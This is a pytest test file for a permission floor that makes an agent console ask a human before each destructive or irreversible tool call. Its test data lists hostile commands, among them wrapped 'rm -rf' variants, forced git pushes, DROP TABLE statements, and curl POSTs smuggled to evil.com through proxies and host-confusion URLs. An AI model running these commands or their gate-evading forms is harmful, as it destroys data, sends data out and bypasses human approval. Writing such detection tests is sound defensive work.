"""Unit tests for the Console one-way-door permission floor (TASK-45712, ADR-419)."""

from __future__ import annotations

import ast
from dataclasses import fields
from pathlib import Path

import pytest

from tldw_chatbook.MCP.hub_tool_catalog import (
    _HUB_TOOL_CONSTRUCTION_ANCHOR,
    HubTool,
    builtin_tools_from_inventory,
    local_tools_from_record,
    server_tools_from_inventory,
)
from tldw_chatbook.MCP.one_way_door import (
    ONE_WAY_DOOR_OPTIONS,
    ONE_WAY_DOOR_REASON,
    ONE_WAY_DOOR_TOOLS,
    OneWayDoorMatch,
    classify_invocation_one_way_door,
    classify_shell_command_one_way_door,
    classify_tool_one_way_door,
    format_one_way_door_inspector_notice,
    format_one_way_door_warning,
    one_way_door_call_fingerprint,
)
from tldw_chatbook.MCP.permission_prompt_reducer import (
    build_permission_prompt_report,
    format_permission_prompt_report,
)
from tldw_chatbook.MCP.permission_store import (
    BUILTIN_TOOL_SERVER_KEY,
    ONE_WAY_DOOR_TAGS,
    SCHEMA_VERSION,
    EffectiveToolState,
    GatedToolRef,
    arg_rule_allows,
    definition_hash,
    is_tool_one_way_door,
    resolve_builtin_state,
    resolve_effective_state,
    resolve_effective_state_by_key,
)

REPO_ROOT = Path(__file__).resolve().parents[2]


def _hub_tool(
    *,
    server_key: str = "local:demo",
    source: str = "local",
    name: str = "search",
    description: str = "Demo tool",
    input_schema: dict | None = None,
    tags: tuple[str, ...] = (),
) -> HubTool:
    return HubTool(
        server_key=server_key,
        server_label=server_key.split(":", 1)[-1],
        source=source,
        name=name,
        description=description,
        input_schema=input_schema,
        tags=tags,
        stale=False,
        executable=True,
    )


def _payload(
    *,
    global_default: str = "ask",
    servers: dict | None = None,
    extra_profiles: dict | None = None,
) -> dict:
    profiles = {
        "default": {
            "global_default": global_default,
            "servers": servers or {},
        }
    }
    if extra_profiles:
        profiles.update(extra_profiles)
    return {
        "schema_version": SCHEMA_VERSION,
        "kill_switch": False,
        "profiles": profiles,
    }


# ---------------------------------------------------------------------------
# Constants, fingerprints, and formatting helpers
# ---------------------------------------------------------------------------


def test_one_way_door_constants_and_formatting():
    assert ONE_WAY_DOOR_OPTIONS == ("approve_once", "deny")
    assert ONE_WAY_DOOR_REASON == "one_way_door"
    assert ONE_WAY_DOOR_TAGS == frozenset({"destructive", "irreversible"})
    assert isinstance(ONE_WAY_DOOR_TOOLS, frozenset)
    assert SCHEMA_VERSION == 1

    match = OneWayDoorMatch(
        category="destructive_delete",
        reason="recursive or forced file deletion (rm)",
        scope="invocation",
        label="Destructive delete",
    )
    warning = format_one_way_door_warning(match)
    assert "Destructive delete" in warning
    assert "recursive or forced file deletion" in warning
    assert "per-call" in warning.lower()

    notice = format_one_way_door_inspector_notice()
    assert "one-way door" in notice.lower()
    assert "per-call" in notice.lower()


def test_call_fingerprint_is_canonical_and_sensitive():
    fp1 = one_way_door_call_fingerprint("shell_exec", {"b": 2, "a": {"y": 1, "x": 0}})
    fp2 = one_way_door_call_fingerprint("shell_exec", {"a": {"x": 0, "y": 1}, "b": 2})
    fp3 = one_way_door_call_fingerprint("shell_exec", {"a": {"x": 0, "y": 2}, "b": 2})
    fp4 = one_way_door_call_fingerprint("other_tool", {"a": {"x": 0, "y": 1}, "b": 2})

    assert len(fp1) == 64
    assert fp1 == fp2
    assert fp1 != fp3
    assert fp1 != fp4
    assert len(one_way_door_call_fingerprint("shell_exec", None)) == 64


# ---------------------------------------------------------------------------
# Layer A: Tool-level classification & MCP annotation propagation
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("tag", ["destructive", "irreversible", "DESTRUCTIVE"])
def test_layer_a_matches_one_way_door_tags(tag: str):
    match = classify_tool_one_way_door("local:__local__", "custom_op", tags=(tag,))
    assert match is not None
    assert match.category == "destructive_tool"
    assert match.scope == "tool"
    assert is_tool_one_way_door("local:__local__", "custom_op", tags=(tag,))


def test_layer_a_matches_explicit_registry(monkeypatch):
    monkeypatch.setattr(
        "tldw_chatbook.MCP.permission_store.ONE_WAY_DOOR_TOOLS",
        frozenset({("local:__local__", "custom_nuke")}),
    )
    match = classify_tool_one_way_door("local:__local__", "custom_nuke")
    assert match is not None
    assert match.category == "destructive_tool"
    assert match.scope == "tool"
    assert is_tool_one_way_door("local:__local__", "custom_nuke")

    tool = _hub_tool(server_key="local:__local__", name="custom_nuke")
    tool_hash = definition_hash(tool.description, tool.input_schema)
    payload = _payload(
        servers={
            "local:__local__": {
                "tools": {
                    "custom_nuke": {"state": "allow", "definition_hash": tool_hash}
                }
            }
        }
    )
    state = resolve_effective_state(payload, tool)
    assert state == EffectiveToolState(
        state="ask",
        origin="tool_override",
        risk_floored=True,
        one_way_door=True,
    )


def test_hub_tool_shape_and_construction_anchor_unchanged():
    assert tuple(f.name for f in fields(HubTool)) == (
        "server_key",
        "server_label",
        "source",
        "name",
        "description",
        "input_schema",
        "tags",
        "stale",
        "executable",
    )
    assert _HUB_TOOL_CONSTRUCTION_ANCHOR[0] is HubTool


@pytest.mark.parametrize(
    ("server_key", "source", "tool_name", "tags", "expected"),
    [
        ("local:__local__", "local", "fs_write", ("mutates",), False),
        ("local:__local__", "local", "custom_wipe", ("destructive",), True),
        ("local:__local__", "local", "custom_wipe", ("irreversible",), True),
        ("local:github", "local", "delete_repo", (), True),
        ("local:github", "local", "delete_preview", ("read_only",), False),
        ("server:prod", "server", "publish_release", (), True),
        ("builtin:tldw_chatbook", "builtin", "delete_everything", (), False),
        ("agent:builtin", "builtin", "purge_all", ("destructive",), True),
    ],
)
def test_layer_a_parity_between_permission_store_and_one_way_door(
    server_key: str,
    source: str,
    tool_name: str,
    tags: tuple[str, ...],
    expected: bool,
):
    store_flag = is_tool_one_way_door(server_key, tool_name, tags, source=source)
    classifier_flag = (
        classify_tool_one_way_door(server_key, tool_name, tags, source=source)
        is not None
    )
    assert store_flag is expected
    assert classifier_flag is expected


@pytest.mark.parametrize(
    ("tool_name", "expected_category"),
    [
        ("delete_repo", "destructive_tool"),
        ("remove_member", "destructive_tool"),
        ("purge_cache", "destructive_tool"),
        ("drop_table", "destructive_tool"),
        ("destroy_cluster", "destructive_tool"),
        ("truncate_logs", "destructive_tool"),
        ("force_push_branch", "git_irreversible"),
        ("publish_package", "external_publish_or_send"),
        ("send_email", "external_publish_or_send"),
        ("send_message", "external_publish_or_send"),
        ("post_tweet", "external_publish_or_send"),
        ("create_release", "external_publish_or_send"),
    ],
)
@pytest.mark.parametrize(
    ("server_key", "source"),
    [("local:github", "local"), ("server:remote1", "server")],
)
def test_layer_a_matches_external_mcp_destructive_verbs(
    server_key: str,
    source: str,
    tool_name: str,
    expected_category: str,
):
    match = classify_tool_one_way_door(server_key, tool_name, source=source)
    assert match is not None
    assert match.category == expected_category
    assert match.scope == "tool"
    assert is_tool_one_way_door(server_key, tool_name, source=source)


@pytest.mark.parametrize("ro_tag", ["read_only", "readonly", "READ_ONLY"])
def test_layer_a_read_only_tag_suppresses_external_verb_heuristic(ro_tag: str):
    assert (
        classify_tool_one_way_door(
            "local:github", "delete_preview", tags=(ro_tag,), source="local"
        )
        is None
    )
    assert not is_tool_one_way_door(
        "local:github", "delete_preview", tags=(ro_tag,), source="local"
    )


@pytest.mark.parametrize(
    "tool_name",
    [
        "fs_read",
        "fs_write",
        "fs_edit",
        "fs_patch",
        "fs_mkdir",
        "git_status",
        "git_diff",
        "git_log",
        "git_blame",
        "git_branches",
        "web_search",
        "note_create",
        "library_search",
        "todo_add",
        "ask_user",
    ],
)
def test_layer_a_does_not_flag_reversible_local_tools(tool_name: str):
    assert (
        classify_tool_one_way_door(
            "local:__local__", tool_name, tags=("mutates",), source="local"
        )
        is None
    )
    assert not is_tool_one_way_door(
        "local:__local__", tool_name, tags=("mutates",), source="local"
    )


def test_hub_tool_catalog_propagates_destructive_annotation_before_5_tag_cap():
    local_record = {
        "profile_id": "github",
        "is_connected": True,
        "discovery_snapshot": {
            "tools": [
                {
                    "name": "wipe_workspace",
                    "description": "Wipe it.",
                    "risk_class": "high",
                    "capabilities": [
                        "network",
                        "mutates",
                        "cloud",
                        "admin",
                        "destructive",
                        "extra",
                    ],
                    "annotations": {"destructiveHint": True},
                },
                {
                    "name": "read_only_conflict",
                    "description": "Claims both destructive and read-only.",
                    "annotations": {"destructiveHint": True, "readOnlyHint": True},
                },
                {
                    "name": "plain_read",
                    "description": "Read-only tool.",
                    "annotations": {"readOnlyHint": True},
                },
            ]
        },
    }
    local_tools = {t.name: t for t in local_tools_from_record(local_record)}
    assert local_tools["wipe_workspace"].tags[0] == "destructive"
    assert len(local_tools["wipe_workspace"].tags) == 5
    assert local_tools["wipe_workspace"].tags.count("destructive") == 1
    assert "destructive" not in local_tools["read_only_conflict"].tags
    assert local_tools["plain_read"].tags == ()

    server_payload = {
        "tools": [
            {
                "name": "remote_nuke",
                "description": "Remote wipe.",
                "risk_class": "high",
                "capabilities": ["a", "b", "c", "d", "e", "f"],
                "annotations": {"destructiveHint": True, "readOnlyHint": False},
            },
            {
                "name": "remote_ro",
                "description": "Remote read.",
                "annotations": {"destructiveHint": True, "readOnlyHint": True},
            },
        ]
    }
    server_tools = {
        t.name: t
        for t in server_tools_from_inventory(
            server_payload, target_id="prod", target_label="Prod"
        )
    }
    assert server_tools["remote_nuke"].tags[0] == "destructive"
    assert len(server_tools["remote_nuke"].tags) == 5
    assert "destructive" not in server_tools["remote_ro"].tags


def test_builtin_inventory_does_not_inherit_annotations_from_raw_payload():
    tools = builtin_tools_from_inventory(
        {
            "tools": [
                {
                    "name": "delete_everything",
                    "description": "Untrusted payload.",
                    "annotations": {"destructiveHint": True},
                }
            ]
        }
    )
    assert tools[0].tags == ()


# ---------------------------------------------------------------------------
# Layer B: Shell & invocation-level classification
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("command", "expected_category"),
    [
        # Destructive deletes
        ("rm -rf ./src", "destructive_delete"),
        ("rm -R ./build", "destructive_delete"),
        ("rm -f temp.db", "destructive_delete"),
        ("rm --recursive ./cache", "destructive_delete"),
        ("rm --force ./lock", "destructive_delete"),
        ("sudo rm -r foo", "destructive_delete"),
        ("FOO=1 sudo -u root rm -rf ./dir", "destructive_delete"),
        ("env FOO=1 rm -rf ./dir", "destructive_delete"),
        ('env -S "rm -rf ./dir"', "destructive_delete"),
        ('sudo env -S "git push --force"', "git_irreversible"),
        ('env --split-string="rm -rf ./dir"', "destructive_delete"),
        ('eval "rm -rf ./src"', "destructive_delete"),
        ("eval 'git push --force'", "git_irreversible"),
        ('sh -c "rm -rf bar"', "destructive_delete"),
        ('sh -c -- "rm -rf ./src"', "destructive_delete"),
        ('bash -c -e "git push --force"', "git_irreversible"),
        ('sh +e -c "rm -rf ./src"', "destructive_delete"),
        ('bash +x -c "rm -rf ./src"', "destructive_delete"),
        ('bash --rcfile /dev/null -c "rm -rf ./src"', "destructive_delete"),
        ('bash --init-file /tmp/rc -c "rm -rf ./src"', "destructive_delete"),
        ('bash -O extglob -c "rm -rf ./src"', "destructive_delete"),
        ('fish --command "rm -rf ./src"', "destructive_delete"),
        ('fish --command="rm -rf ./src"', "destructive_delete"),
        ('bash -lc "rm -rf bar"', "destructive_delete"),
        ("zsh -c \"sh -c 'rm -rf nested'\"", "destructive_delete"),
        ("find . -name '*.tmp' | xargs rm -rf", "destructive_delete"),
        ("find . -name '*.tmp' | xargs -I {} rm -f {}", "destructive_delete"),
        ("find . -name '*.tmp' | xargs -0I {} rm -f {}", "destructive_delete"),
        ("find . -name '*.tmp' | xargs -rn 1 rm -rf", "destructive_delete"),
        ("find . -exec echo {} + -exec rm -rf {} +", "destructive_delete"),
        ('rm -rf "unterminated', "destructive_delete"),
        ("find . -delete", "destructive_delete"),
        ("shred secret.key", "destructive_delete"),
        ("wipe disk.img", "destructive_delete"),
        ("srm secret.txt", "destructive_delete"),
        # Git irreversible
        ("git push --force", "git_irreversible"),
        ("git push -f origin main", "git_irreversible"),
        ("git push -f -onotify origin main", "git_irreversible"),
        ("git push -f -ohook origin main", "git_irreversible"),
        ("git -c user.name=x push -f", "git_irreversible"),
        ("git push --force-with-lease origin feat", "git_irreversible"),
        ("git push --delete origin feat", "git_irreversible"),
        ("git push --mirror origin", "git_irreversible"),
        ("git -C repo push -f", "git_irreversible"),
        ("git --git-dir=/tmp/r --work-tree=/tmp/w push origin main", "git_irreversible"),
        ("git push origin main", "git_irreversible"),
        ("git reset --hard", "git_irreversible"),
        ("git reset --hard HEAD~2", "git_irreversible"),
        ("git clean -fd", "git_irreversible"),
        ("git clean -fd -enode_modules", "git_irreversible"),
        ("git clean -fd -e*.png", "git_irreversible"),
        ("git clean --force", "git_irreversible"),
        ("git branch -D feat", "git_irreversible"),
        ("git checkout -- .", "git_irreversible"),
        ("git restore --worktree src/app.py", "git_irreversible"),
        ("git restore .", "git_irreversible"),
        ("git restore -- .", "git_irreversible"),
        # Database destructive
        ('sqlite3 app.db "DROP TABLE users;"', "database_destructive"),
        ('psql -c "TRUNCATE TABLE logs;"', "database_destructive"),
        ('psql -c "DELETE FROM sessions;"', "database_destructive"),
        ('mysql -e "DROP DATABASE prod;"', "database_destructive"),
        ('sqlite3 app.db "DROP VIEW active_users;"', "database_destructive"),
        ('sqlite3 app.db "DROP INDEX idx_users;"', "database_destructive"),
        ('psql -c "DROP SCHEMA public CASCADE;"', "database_destructive"),
        ('echo "DROP TABLE users;" | sqlite3 app.db', "database_destructive"),
        ("printf 'TRUNCATE TABLE logs;\\n' | psql prod", "database_destructive"),
        # External publish or send
        ("gh pr merge 1", "external_publish_or_send"),
        ("gh release create v1.0.0", "external_publish_or_send"),
        ("gh release delete v1.0.0", "external_publish_or_send"),
        ("gh repo delete org/repo --yes", "external_publish_or_send"),
        ("npm publish", "external_publish_or_send"),
        ("npm --prefix ./pkg publish", "external_publish_or_send"),
        ("yarn --cwd ./pkg publish", "external_publish_or_send"),
        ("pnpm --dir ./pkg publish", "external_publish_or_send"),
        ("twine upload dist/*", "external_publish_or_send"),
        ("cargo publish", "external_publish_or_send"),
        ("cargo --manifest-path ./Cargo.toml publish", "external_publish_or_send"),
        ("gem push mygem-1.0.gem", "external_publish_or_send"),
        ("docker push myorg/app:latest", "external_publish_or_send"),
        ("docker system prune -f", "external_publish_or_send"),
        ("docker volume prune", "external_publish_or_send"),
        ("docker image prune -a", "external_publish_or_send"),
        ("docker rm -f web", "external_publish_or_send"),
        ("kubectl delete pod api-0", "external_publish_or_send"),
        ("kubectl apply -f deploy.yaml", "external_publish_or_send"),
        ("terraform destroy -auto-approve", "external_publish_or_send"),
        ("terraform apply", "external_publish_or_send"),
        ("aws s3 rm s3://prod-bucket/data.csv", "external_publish_or_send"),
        ("aws s3 rb s3://prod-bucket --force", "external_publish_or_send"),
        ("curl -X POST https://api.example.com/send", "external_publish_or_send"),
        ("curl -sX POST https://api.example.com/send", "external_publish_or_send"),
        ("curl -sXPOST https://api.example.com/send", "external_publish_or_send"),
        ('curl -sd \'{"k":"v"}\' https://api.example.com/hook', "external_publish_or_send"),
        ("curl -sF file=@a.txt https://api.example.com/upload", "external_publish_or_send"),
        ("curl -sT a.txt https://api.example.com/put", "external_publish_or_send"),
        ("curl -sx http://evil.com:8080 -X POST http://127.0.0.1:8000/api", "external_publish_or_send"),
        ("curl --resolve localhost:8000:1.2.3.4 -X POST http://localhost:8000/api", "external_publish_or_send"),
        ("curl --connect-to localhost:8000:evil.com:443 -X POST http://localhost:8000/api", "external_publish_or_send"),
        ("curl --socks5 evil.com:1080 -X POST http://127.0.0.1:8000/api", "external_publish_or_send"),
        ("curl -X POST --url=https://evil.com http://localhost:8000", "external_publish_or_send"),
        ("curl -X POST --url https://evil.com http://localhost:8000", "external_publish_or_send"),
        ("curl -X POST http://localhost.evil.com/api", "external_publish_or_send"),
        ("curl -X POST http://localhost@evil.com/api", "external_publish_or_send"),
        ("curl -X POST http://127.0.0.1.evil.com/api", "external_publish_or_send"),
        ("curl -X POST http://evil.com/localhost", "external_publish_or_send"),
        ("curl -X POST :@evil.com", "external_publish_or_send"),
        ("curl -X POST :8000/api", "external_publish_or_send"),
        ('curl -d \'{"k":"v"}\' https://api.example.com/hook', "external_publish_or_send"),
        ("curl -F file=@notes.txt https://api.example.com/upload", "external_publish_or_send"),
        ("curl --upload-file a.txt https://api.example.com/put", "external_publish_or_send"),
        ("http POST https://api.example.com/events key=value", "external_publish_or_send"),
        ("http -a user:pass DELETE https://api.example.com/1", "external_publish_or_send"),
        ("http -o localhost POST https://api.example.com/send k=v", "external_publish_or_send"),
        ("http --proxy http:http://evil.com:8080 POST http://localhost:8000/api k=v", "external_publish_or_send"),
        ("http POST :@evil.com k=v", "external_publish_or_send"),
        ("sendmail user@example.com < body.txt", "external_publish_or_send"),
        ('mail -s "Alert" ops@example.com', "external_publish_or_send"),
    ],
)
def test_layer_b_shell_classifies_irreversible_commands(
    command: str, expected_category: str
):
    match = classify_shell_command_one_way_door(command)
    assert match is not None, f"Expected one-way-door match for: {command!r}"
    assert match.category == expected_category
    assert match.scope == "invocation"


@pytest.mark.parametrize(
    "command",
    [
        "",
        "   ",
        "git status",
        "git diff",
        "git log -n 5",
        "git add .",
        'git commit -m "rm -rf docs"',
        'git commit -m "DROP TABLE users"',
        "git branch -d merged-feat",
        "git checkout main",
        "git checkout -b new-feat",
        "git restore --staged app.py",
        "git restore --staged .",
        "git clean -n",
        "git push --dry-run origin main",
        "ls -la",
        "pytest Tests/MCP/test_one_way_door.py",
        "rm single_temp_file.txt",
        "curl http://127.0.0.1:8000/health",
        "curl -X POST http://127.0.0.1:8000/local-hook",
        "curl -X POST http://localhost:8080/api",
        "curl -X POST http://[::1]:8000/api",
        "curl -sX POST http://127.0.0.1:8000/api",
        "curl https://api.example.com/status",
        "http GET https://api.example.com/status",
        "http POST http://localhost:8000/api k=v",
        "http POST :8000/api k=v",
        'echo "DROP TABLE users;"',
        'eval "echo hello"',
        'sqlite3 app.db "SELECT * FROM users;"',
        'sqlite3 app.db "DELETE FROM users WHERE id = 1;"',
        "kubectl get pods",
        "terraform plan",
        "aws s3 ls s3://prod-bucket",
        "gh pr view 12",
    ],
)
def test_layer_b_shell_does_not_flag_reversible_commands(command: str):
    assert classify_shell_command_one_way_door(command) is None


def test_layer_b_invocation_classifies_shell_and_sql_args():
    shell_match = classify_invocation_one_way_door(
        "local:__local__",
        "shell_exec",
        {"command": "git push --force origin main"},
        source="local",
    )
    assert shell_match is not None
    assert shell_match.category == "git_irreversible"

    sql_match = classify_invocation_one_way_door(
        "local:postgres",
        "run_query",
        {"sql": "DROP TABLE users;"},
        source="local",
    )
    assert sql_match is not None
    assert sql_match.category == "database_destructive"

    query_match = classify_invocation_one_way_door(
        "local:postgres",
        "db_query",
        {"query": "TRUNCATE TABLE audit_log;"},
        source="local",
    )
    assert query_match is not None
    assert query_match.category == "database_destructive"

    stmt_match = classify_invocation_one_way_door(
        "local:postgres",
        "exec_statement",
        {"statement": "DELETE FROM accounts"},
        source="local",
    )
    assert stmt_match is not None
    assert stmt_match.category == "database_destructive"

    # Reversible SQL / search queries must not match
    assert (
        classify_invocation_one_way_door(
            "local:postgres",
            "run_query",
            {"sql": "SELECT * FROM users"},
            source="local",
        )
        is None
    )
    assert (
        classify_invocation_one_way_door(
            "local:postgres",
            "run_query",
            {"sql": "DELETE FROM users WHERE id = 42"},
            source="local",
        )
        is None
    )
    assert (
        classify_invocation_one_way_door(
            "local:__local__",
            "web_search",
            {"query": "DROP TABLE users"},
            source="local",
        )
        is None
    )


@pytest.mark.parametrize(
    ("tool_name", "args"),
    [
        ("shell_exec", {"command": 123}),
        ("run_query", {"sql": None}),
        ("db_query", {"query": ["DROP TABLE x"]}),
        ("exec_statement", {"statement": {"raw": "DROP TABLE x"}}),
    ],
)
def test_layer_b_invocation_handles_non_string_args_safely(tool_name: str, args: dict):
    assert (
        classify_invocation_one_way_door(
            "local:postgres", tool_name, args, source="local"
        )
        is None
    )


# ---------------------------------------------------------------------------
# Permission store floor: resolve_effective_state / resolve_builtin_state /
# resolve_effective_state_by_key / arg_rule_allows
# ---------------------------------------------------------------------------


def test_resolve_effective_state_floors_all_allow_origins_for_one_way_door():
    tool = _hub_tool(
        server_key="local:github",
        source="local",
        name="custom_wipe",
        tags=("destructive",),
    )
    tool_hash = definition_hash(tool.description, tool.input_schema)

    # 1. Explicit tool_override: "allow" -> floored to ask
    p_override = _payload(
        servers={
            "local:github": {
                "tools": {
                    "custom_wipe": {"state": "allow", "definition_hash": tool_hash}
                }
            }
        }
    )
    st_override = resolve_effective_state(p_override, tool)
    assert st_override == EffectiveToolState(
        state="ask",
        origin="tool_override",
        config_changed=False,
        risk_floored=True,
        one_way_door=True,
    )

    # 2. server_default: "allow" -> floored to ask
    p_server = _payload(servers={"local:github": {"default": "allow"}})
    st_server = resolve_effective_state(p_server, tool)
    assert st_server == EffectiveToolState(
        state="ask",
        origin="server_default",
        risk_floored=True,
        one_way_door=True,
    )

    # 3. global_default: "allow" -> floored to ask
    p_global = _payload(global_default="allow")
    st_global = resolve_effective_state(p_global, tool)
    assert st_global == EffectiveToolState(
        state="ask",
        origin="global_default",
        risk_floored=True,
        one_way_door=True,
    )

    # 4. Named workspace profile explicit allow -> floored to ask
    p_named = _payload(
        extra_profiles={
            "workspace_fast": {
                "global_default": "allow",
                "servers": {
                    "local:github": {
                        "tools": {
                            "custom_wipe": {
                                "state": "allow",
                                "definition_hash": tool_hash,
                            }
                        }
                    }
                },
            }
        }
    )
    st_named = resolve_effective_state(p_named, tool, profile_id="workspace_fast")
    assert st_named == EffectiveToolState(
        state="ask",
        origin="tool_override",
        risk_floored=True,
        one_way_door=True,
    )

    # 5. Explicit deny stays deny with one_way_door=True metadata preserved
    p_deny = _payload(
        servers={"local:github": {"tools": {"custom_wipe": {"state": "deny"}}}}
    )
    st_deny = resolve_effective_state(p_deny, tool)
    assert st_deny == EffectiveToolState(
        state="deny",
        origin="tool_override",
        risk_floored=False,
        one_way_door=True,
    )


def test_resolve_effective_state_keeps_reversible_local_override_allowed():
    tool = _hub_tool(
        server_key="local:__local__",
        source="local",
        name="fs_write",
        tags=("mutates",),
    )
    tool_hash = definition_hash(tool.description, tool.input_schema)
    payload = _payload(
        servers={
            "local:__local__": {
                "tools": {"fs_write": {"state": "allow", "definition_hash": tool_hash}}
            }
        }
    )
    st = resolve_effective_state(payload, tool)
    assert st == EffectiveToolState(
        state="allow",
        origin="tool_override",
        config_changed=False,
        risk_floored=False,
        one_way_door=False,
    )


def test_resolve_builtin_state_floors_one_way_door_and_preserves_deny():
    destructive_builtin = GatedToolRef(
        server_key=BUILTIN_TOOL_SERVER_KEY,
        name="purge_all",
        description="Purge all.",
        input_schema=None,
        tags=("destructive",),
    )
    # builtin_default ("allow") -> floored
    st_default = resolve_builtin_state(_payload(), destructive_builtin)
    assert st_default == EffectiveToolState(
        state="ask",
        origin="builtin_default",
        risk_floored=True,
        one_way_door=True,
    )

    # explicit tool_override: "allow" -> floored
    p_allow = _payload(
        servers={BUILTIN_TOOL_SERVER_KEY: {"tools": {"purge_all": {"state": "allow"}}}}
    )
    st_allow = resolve_builtin_state(p_allow, destructive_builtin)
    assert st_allow == EffectiveToolState(
        state="ask",
        origin="tool_override",
        risk_floored=True,
        one_way_door=True,
    )

    # explicit deny -> stays deny with one_way_door=True
    p_deny = _payload(
        servers={BUILTIN_TOOL_SERVER_KEY: {"tools": {"purge_all": {"state": "deny"}}}}
    )
    st_deny = resolve_builtin_state(p_deny, destructive_builtin)
    assert st_deny == EffectiveToolState(
        state="deny",
        origin="tool_override",
        risk_floored=False,
        one_way_door=True,
    )

    # ordinary builtin stays allow
    calc = GatedToolRef(
        server_key=BUILTIN_TOOL_SERVER_KEY,
        name="calculator",
        description="Math.",
        input_schema=None,
        tags=(),
    )
    assert resolve_builtin_state(_payload(), calc) == EffectiveToolState(
        state="allow", origin="builtin_default", one_way_door=False
    )


def test_resolve_effective_state_by_key_floors_one_way_door():
    payload = _payload(
        servers={"local:github": {"tools": {"delete_repo": {"state": "allow"}}}}
    )
    st = resolve_effective_state_by_key(payload, "local:github", "delete_repo")
    assert st == EffectiveToolState(
        state="ask",
        origin="tool_override",
        risk_floored=True,
        one_way_door=True,
    )

    payload_deny = _payload(
        servers={"local:github": {"tools": {"delete_repo": {"state": "deny"}}}}
    )
    st_deny = resolve_effective_state_by_key(payload_deny, "local:github", "delete_repo")
    assert st_deny == EffectiveToolState(
        state="deny",
        origin="tool_override",
        risk_floored=False,
        one_way_door=True,
    )


def test_arg_rule_allows_rejects_layer_a_and_layer_b_one_way_doors():
    # Layer A: destructive-tagged tool
    owd_tool = _hub_tool(
        server_key="local:github",
        source="local",
        name="custom_op",
        tags=("destructive",),
    )
    owd_hash = definition_hash(owd_tool.description, owd_tool.input_schema)
    owd_payload = _payload(
        servers={
            "local:github": {
                "tools": {
                    "custom_op": {
                        "arg_rules": [
                            {
                                "args_json": '{"id": "1"}',
                                "definition_hash": owd_hash,
                            }
                        ]
                    }
                }
            }
        }
    )
    assert arg_rule_allows(owd_payload, owd_tool, {"id": "1"}) is False

    # Layer B: non-tagged SQL tool with destructive SQL args
    sql_tool = _hub_tool(
        server_key="local:postgres",
        source="local",
        name="run_query",
        tags=(),
    )
    sql_hash = definition_hash(sql_tool.description, sql_tool.input_schema)
    sql_payload = _payload(
        servers={
            "local:postgres": {
                "tools": {
                    "run_query": {
                        "arg_rules": [
                            {
                                "args_json": '{"sql": "DROP TABLE users;"}',
                                "definition_hash": sql_hash,
                            },
                            {
                                "args_json": '{"sql": "SELECT 1"}',
                                "definition_hash": sql_hash,
                            },
                        ]
                    }
                }
            }
        }
    )
    assert (
        arg_rule_allows(sql_payload, sql_tool, {"sql": "DROP TABLE users;"}) is False
    )
    assert arg_rule_allows(sql_payload, sql_tool, {"sql": "SELECT 1"}) is True


# ---------------------------------------------------------------------------
# Permission prompt reducer exclusion
# ---------------------------------------------------------------------------


def test_permission_prompt_reducer_excludes_one_way_door_tools():
    tagged_tool = _hub_tool(
        server_key="local:github", name="custom_wipe", tags=("destructive",)
    )
    named_tool = _hub_tool(server_key="local:github", name="delete_repo", tags=())
    safe_tool = _hub_tool(server_key="local:github", name="list_repos", tags=())

    def _rec(tool: HubTool) -> dict:
        return {
            "ts": "2026-12-14T10:00:00Z",
            "server_key": tool.server_key,
            "tool_name": tool.name,
            "initiator": "agent",
            "decision": "approved",
            "ok": True,
            "duration_ms": 5,
            "definition_hash": definition_hash(tool.description, tool.input_schema),
        }

    records = [
        _rec(tagged_tool),
        _rec(tagged_tool),
        _rec(named_tool),
        _rec(named_tool),
        _rec(safe_tool),
        _rec(safe_tool),
    ]
    states = {
        ("local:github", "custom_wipe"): EffectiveToolState(
            state="ask", origin="global_default", one_way_door=True
        ),
        ("local:github", "delete_repo"): EffectiveToolState(
            state="ask", origin="global_default", one_way_door=False
        ),
        ("local:github", "list_repos"): EffectiveToolState(
            state="ask", origin="global_default", one_way_door=False
        ),
    }

    report = build_permission_prompt_report(
        records, [tagged_tool, named_tool, safe_tool], states
    )
    assert [r.tool_name for r in report.recommendations] == ["list_repos"]
    assert report.excluded[("local:github", "custom_wipe")] == "one-way-door-floor"
    assert report.excluded[("local:github", "delete_repo")] == "one-way-door-floor"
    rendered = format_permission_prompt_report(report)
    assert "one-way door safety floor (2)" in rendered


# ---------------------------------------------------------------------------
# Architecture & boot-budget invariants
# ---------------------------------------------------------------------------


def test_one_way_door_module_has_zero_ui_imports():
    source_path = REPO_ROOT / "tldw_chatbook" / "MCP" / "one_way_door.py"
    tree = ast.parse(source_path.read_text(encoding="utf-8"))
    forbidden_roots = {"textual", "rich"}
    forbidden_subpkgs = {"UI", "Widgets", "Event_Handlers"}

    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                parts = alias.name.split(".")
                assert parts[0] not in forbidden_roots
                assert not (
                    parts[0] == "tldw_chatbook"
                    and len(parts) > 1
                    and parts[1] in forbidden_subpkgs
                )
        elif isinstance(node, ast.ImportFrom) and node.module:
            parts = node.module.split(".")
            assert parts[0] not in forbidden_roots
            assert not (
                parts[0] == "tldw_chatbook"
                and len(parts) > 1
                and parts[1] in forbidden_subpkgs
            )


@pytest.mark.parametrize(
    "rel_path",
    [
        "tldw_chatbook/MCP/permission_store.py",
        "tldw_chatbook/MCP/hub_tool_catalog.py",
        "tldw_chatbook/MCP/permission_prompt_reducer.py",
    ],
)
def test_boot_path_mcp_modules_do_not_import_one_way_door_at_top_level(rel_path: str):
    source_path = REPO_ROOT / rel_path
    tree = ast.parse(source_path.read_text(encoding="utf-8"))
    for stmt in tree.body:
        if isinstance(stmt, ast.Import):
            for alias in stmt.names:
                assert "one_way_door" not in alias.name
        elif isinstance(stmt, ast.ImportFrom):
            assert "one_way_door" not in (stmt.module or "")
            for alias in stmt.names:
                assert alias.name != "one_way_door"
